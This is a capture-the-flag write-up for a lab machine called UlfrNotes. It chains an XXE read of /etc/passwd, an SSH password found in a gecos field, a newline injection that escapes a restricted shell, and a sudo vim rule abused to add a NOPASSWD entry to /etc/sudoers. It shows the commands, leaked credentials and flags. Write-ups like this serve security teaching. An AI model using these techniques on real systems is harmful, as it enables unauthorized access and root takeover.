![cover](images/ulfrnotes/cover.jpg)

## Overview

UlfrNotes is an Express app with an XML note import. The chain is an XXE read of /etc/passwd, a gecos field that leaks the SSH password, a restricted shell with a newline filter bypass, and a sudo vim rule with an exact argv match. Both flags.

## Recon

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.x.x
PORT     STATE SERVICE
22/tcp   open  ssh
PORT/tcp open  http      # the notes app
$ curl -s http://target:PORT/login | grep -o "<title>[^<]*"
$ # login admin:password, POST /notes parses XML bodies
```

## Foothold: XXE in the notes import

The POST /notes route parses the XML body with libxml entity resolution. Network entities come back empty because of NONET, but file:// reads work, and www-data can read /etc/passwd:

```bash
$ curl -s -X POST http://target:PORT/notes -b cookie.txt \
  -H "Content-Type: application/xml" --data @xxe.xml
... TL:x:1000:1000:n3sTc0n83k)m,...
```

The user TL has the SSH password sitting in the gecos field. The entrypoint script at / reveals the flag contract: FLAG_USER lands at /home/TL/flag.txt and FLAG_ROOT at /root/flag.txt, both 400.

## Enumeration: the restricted shell

SSH drops into /usr/local/bin/tlsh, a 1.1KB bash script rather than a binary. It whitelists ls, pwd, id and cat, rejects a set of shell metacharacters with grep, then runs the line through bash -c. The filter misses newlines, and the whitelist only checks the first word:

```bash
$ ssh host $'id\ncat flag.txt'
uid=1000(tl)
nestcon{ns3m_user_ecf923a72ac0}
```

The newline injection works because grep scans the raw line and \n is not in the rejected character class, while the whitelist check only inspects the first word of each line.

## Privilege escalation: sudo vim

sudo -l gives (root) NOPASSWD: /usr/bin/vim /etc/sudoers with an exact argv match, so extra arguments fall out of the rule. Driving vim through a pty with delayed keystrokes appends tl to the sudoers file:

```bash
$ sudo /usr/bin/vim /etc/sudoers
:append
tl ALL=(ALL:ALL) NOPASSWD: ALL
.
:wq!
$ sudo cat /root/flag.txt
nestcon{ns3m_root_8284e9e3dc8e}
```

Details that matter: vim marks the file readonly so the write needs the bang, a crashed session leaves a .swp file that only triggers the recovery warning, and the keystrokes need 0.5 to 1 second delays through the pty.
